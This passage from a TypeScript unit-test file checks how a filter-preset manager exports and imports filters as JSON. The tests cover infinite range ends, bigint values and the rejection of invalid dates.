      const fresh = new FilterPresetManager();
      const result = fresh.importFromJSON(json, { allowRawSQL: true });
      expect(result.imported).toBe(1);
      expect(result.errors).toEqual([]);

      const actions = mockActions();
      fresh.load(fresh.getPresets()[0].id, actions);
      const loaded = (actions.loadFilterPreset as ReturnType<typeof vi.fn>).mock.calls[0][0];
      expect(loaded).toHaveLength(filters.length);
      expect(loaded.map((f: Filter) => f.type).sort()).toEqual([
        'not-null',
        'not-set',
        'null',
        'pattern',
        'point',
        'range',
        'raw-sql',
        'set',
      ]);
    });
  });

  // ==========================================
  // Values JSON has no form for
  // ==========================================

  describe('values JSON cannot hold', () => {
    /** The filters `file`'s first preset puts in force. */
    function loaded(file: string): Filter[] {
      const fresh = new FilterPresetManager();
      expect(fresh.importFromJSON(file)).toEqual({ imported: 1, errors: [] });
      const actions = mockActions();
      fresh.load(fresh.getPresets()[0].id, actions);
      return (actions.loadFilterPreset as ReturnType<typeof vi.fn>).mock.calls[0][0];
    }

    it('keeps "greater than" and "less than" through export and import', () => {
      // As the filter panel makes them.
      const filters: Filter[] = [
        { type: 'range', column: 'price', min: 50, max: Infinity },
        { type: 'range', column: 'qty', min: -Infinity, max: 10, maxInclusive: true },
        { type: 'range', column: 'day', min: new Date('2024-01-15'), max: Infinity },
      ];
      manager.save('Open', filters);
      expect(loaded(manager.exportToJSON())).toEqual(filters);
    });

    it('reads the open end of a file exported before', () => {
      const file = JSON.stringify({
        version: 1,
        presets: [
          {
            name: 'P',
            filters: [{ type: 'range', column: 'price', min: 50, max: null, minExclusive: true }],
          },
        ],
      });
      expect(loaded(file)).toEqual([
        { type: 'range', column: 'price', min: 50, max: Infinity, minExclusive: true },
      ]);
    });

    it('writes a bigint as its digits, which DuckDB reads as the type of the column', () => {
      manager.save('Ids', [
        { type: 'set', column: 'id', values: [9007199254740993n, 2] },
      ] as unknown as Filter[]);
      expect(loaded(manager.exportToJSON())).toEqual([
        { type: 'set', column: 'id', values: ['9007199254740993', 2] },
      ]);
    });

    it('refuses a date that does not exist, which no session could be saved with', () => {
      const day = (date: string) => ({ __date__: date });
      const file = JSON.stringify({
        version: 1,
        presets: [
          {
            name: 'Some',
            filters: [
              { type: 'range', column: 'a', min: day('2024-13-45'), max: day('2024-02-15') },
              { type: 'range', column: 'b', min: day('2024-01-15'), max: day('soon') },
              { type: 'point', column: 'c', value: day('') },
              { type: 'set', column: 'd', values: [1, day('2024-13-45')] },
              { type: 'range', column: 'e', min: day('2024-01-15T00:00:00.000Z'), max: null },
            ],
          },
          { name: 'None', filters: [{ type: 'point', column: 'c', value: day('2024-13-45') }] },
        ],
      });
      expect(manager.importFromJSON(file)).toEqual({
        imported: 1,
        errors: [
          'Preset 0: skipped 4 invalid filter(s)',
          'Preset 1: skipped 1 invalid filter(s)',
          'Preset 1: no valid filters',
        ],
      });
      expect(manager.getPresets()[0].filters.map((f) => f.column)).toEqual(['e']);
    });
  });
});
